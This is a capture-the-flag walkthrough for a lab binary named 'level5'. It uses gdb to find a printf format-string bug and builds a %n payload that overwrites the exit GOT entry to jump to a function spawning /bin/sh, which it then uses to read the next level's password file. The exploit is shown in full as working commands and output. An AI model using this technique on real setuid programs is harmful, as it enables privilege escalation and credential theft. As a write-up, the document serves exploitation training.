# Level 5


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
echo -e '\x38\x98\x04\x08%c%c%134513822d%n' > /tmp/d && cat /tmp/d - | ./level5
```

And inside the program:
```bash
cat /home/user/level6/.pass
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 level5 level5   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 level5 level5  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 level5 level5 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 level6 users  5385 Mar  6  2016 level5
> -rw-r--r--+ 1 level5 level5   65 Sep 23  2015 .pass
> -rw-r--r--  1 level5 level5  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `level5` binary:
```bash
gdb -q ./level5
info function
```

> ```
> 0x08048334  _init
> 0x08048380  printf
> 0x08048380  printf@plt
> 0x08048390  _exit
> 0x08048390  _exit@plt
> 0x080483a0  fgets
> 0x080483a0  fgets@plt
> 0x080483b0  system
> 0x080483b0  system@plt
> 0x080483c0  __gmon_start__
> 0x080483c0  __gmon_start__@plt
> 0x080483d0  exit
> 0x080483d0  exit@plt
> 0x080483e0  __libc_start_main
> 0x080483e0  __libc_start_main@plt
> 0x080483f0  _start
> 0x08048420  __do_global_dtors_aux
> 0x08048480  frame_dummy
> 0x080484a4  o
> 0x080484c2  n
> 0x08048504  main
> 0x08048520  __libc_csu_init
> 0x08048590  __libc_csu_fini
> 0x08048592  __i686.get_pc_thunk.bx
> 0x080485a0  __do_global_ctors_aux
> 0x080485cc  _fini
> ```
> We have 3 functions:
> - o
> - n
> - main


#### Step 3:

- Let's disassemble those functions:

```bash
set pagination off
disassemble o
disassemble n
disassemble main
```

> ```asm
> Dump of assembler code for function o:
>     0x080484a4 <+0>:   push   %ebp
>     0x080484a5 <+1>:   mov    %esp,%ebp
>     0x080484a7 <+3>:   sub    $0x18,%esp
>     0x080484aa <+6>:   movl   $0x80485f0,(%esp)         ; /bin/sh
>     0x080484b1 <+13>:  call   0x80483b0 <system@plt>
>     0x080484b6 <+18>:  movl   $0x1,(%esp)
>     0x080484bd <+25>:  call   0x8048390 <_exit@plt>
> End of assembler dump.
> ```
> This function calls the `system` function with the argument `/bin/sh`. This means that if we can call this function, we will get a shell.

> ```asm
> Dump of assembler code for function n:
>     0x080484c2 <+0>:   push   %ebp
>     0x080484c3 <+1>:   mov    %esp,%ebp
>     0x080484c5 <+3>:   sub    $0x218,%esp
>     0x080484cb <+9>:   mov    0x8049848,%eax
>     0x080484d0 <+14>:  mov    %eax,0x8(%esp)
>     0x080484d4 <+18>:  movl   $0x200,0x4(%esp)
>     0x080484dc <+26>:  lea    -0x208(%ebp),%eax
>     0x080484e2 <+32>:  mov    %eax,(%esp)
>     0x080484e5 <+35>:  call   0x80483a0 <fgets@plt>
>     0x080484ea <+40>:  lea    -0x208(%ebp),%eax
>     0x080484f0 <+46>:  mov    %eax,(%esp)
>     0x080484f3 <+49>:  call   0x8048380 <printf@plt>    ; printf(user_input)
>     0x080484f8 <+54>:  movl   $0x1,(%esp)
>     0x080484ff <+61>:  call   0x80483d0 <exit@plt>
> End of assembler dump.
> ```
> This function is vulnerable to a format string attack because it calls the `printf` function with user input. This means that we can use the `%n` format specifier to write arbitrary values to arbitrary addresses in memory.

> ```asm
> Dump of assembler code for function main:
>     0x08048504 <+0>:   push   %ebp
>     0x08048505 <+1>:   mov    %esp,%ebp
>     0x08048507 <+3>:   and    $0xfffffff0,%esp
>     0x0804850a <+6>:   call   0x80484c2 <n>
>     0x0804850f <+11>:  leave  asm
>     0x08048510 <+12>:  ret
> End of assembler dump.
> ```
> Here the only purpose of the `main` function is to call the `n` function.


#### Step 4:

- Look what address is overwritten by the `printf` function:
```bash
echo -e "ABCD %x %x %x %x" | ./level5
```

> ```
> ABCD 200 b7fd1ac0 b7ff37d0 44434241
> ```
> Here we can see that the 4th argument is overwriting. We can use the `%n` to write the number of characters printed.

- In our case, we want to write the value `0x080484a4` (address of the `o` function) so we need to print `134513828` characters.<br>
  Like this:
```bash
echo -e '%134513827d' > /tmp/5
gdb -q ./level5
b exit
run < /tmp/5
i r $eax
```

> ```
> eax            0x80484a4	134513828
> ```
> The value of the `eax` register is `0x80484a4` which is the address of the `o` function.<br>
> (We need to print `134513827` characters because the `\n` at the end of the input is already counted as 1 character.)

- All that is left to do is to find a `jmp` instruction to jump to the `o` function. And it is located at the address of the `exit` function which is `0x080483d0`.
```bash
disassemble 0x80483d0
```

> ```asm
> Dump of assembler code for function exit@plt:
>     0x080483d0 <+0>:   jmp    *0x8049838   		  ; exit
>     0x080483d6 <+6>:   push   $0x28
>     0x080483db <+11>:  jmp    0x8048370
> End of assembler dump.
> ```


#### Step 5:

- We can now use the `%n` format specifier to write the value of the `eax` register to the address of the `exit` function. This will cause the program to jump to the `o` function when it calls the `exit` function.
```bash
echo -e '\x38\x98\x04\x08%c%c%134513822d%n' > /tmp/5 && cat /tmp/5 - | ./level5
```


#### Step 6:

- Inside the program:
```bash
cat /home/user/level6/.pass
```

And we have the flag!


<br>

[[<<]](/level4/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/level6/walkthrough.md)
